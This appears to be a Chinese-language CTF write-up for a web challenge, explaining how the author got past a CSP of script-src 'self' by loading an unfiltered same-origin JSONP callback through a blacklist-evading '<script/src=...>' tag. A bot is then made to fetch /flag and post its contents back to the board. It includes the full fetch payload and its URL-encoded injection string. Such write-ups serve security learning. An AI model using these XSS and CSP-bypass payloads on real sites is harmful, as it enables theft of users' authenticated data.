# 三真借宝法

访问环境之后提示看源码

```text
<!-- 先辈批注：直书术式者，为庙祝所划；外引他山者，为法阵所阻。唯同源之响可入。 -->
```

“直书”是内联脚本，“外引”是外部脚本，“唯同源”说明只剩同源一条路。

看响应头，CSP 是：

```text
default-src 'none'; script-src 'self'; connect-src 'self'; img-src * data:; ...
```

`script-src 'self'` 正好对上“唯同源之响可入”：内联 `<script>`、`onerror`、外部脚本都不行，得找一个站内的、能返回 JS 的地址。顺手访问 `/flag` 是 403“只有三真先辈的月令可以翻阅万法宝箓”，目标就是让 Bot 带着 Cookie 去读。

结合CSP再扫一下路径，试到 `/jsonp?callback=test` 返回：

```text
test({"ok":true,"method":"三真借宝法"});
```

`Content-Type: application/javascript`，callback 完全没过滤——这就是“月镜无眼，唤其名则应”。

于是 `<script src="/jsonp?callback=<任意JS>">` 就成了同源 JS，CSP 绕过点找到

之后就是把`<script>`塞进页面，由于有黑名单，`<script>和</script>`行不通，多尝试一下可以发现两个：

- `<script/src=...>`：`script` 后面跟 `/`，不匹配

- `</script/>`：同样不匹配，而且浏览器能正常闭合

所以正文：

```text
<script/src=/jsonp?callback=<URL编码的JS>></script/>
```

payload 里只写 `fetch('/submit',...)`，发帖后 `/report` 该帖，首页出现 `EXEC` 帖就说明 JSONP 和同源 fetch 都通了

正式 payload 读`/flag`再投回`/submit`

```javascript
fetch('/flag')
  .then(r => r.text())
  .then(t => fetch('/submit', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: 'title=FLAG&content=' + encodeURIComponent(t)
  }));
```

把整段 JS 用 encodeURIComponent 编码后填进 callback

```bash
<script/src=/jsonp?callback=fetch('%2Fflag').then(r%3D%3Er.text()).then(t%3D%3Efetch('%2Fsubmit'%2C%7Bmethod%3A'POST'%2Cheaders%3A%7B'Content-Type'%3A'application%2Fx-www-form-urlencoded'%7D%2Cbody%3A'title%3DFLAG%26content%3D'%2BencodeURIComponent(t)%7D))%3B></script/>
```

封贴，叩问，然后主页就能有FLAG帖
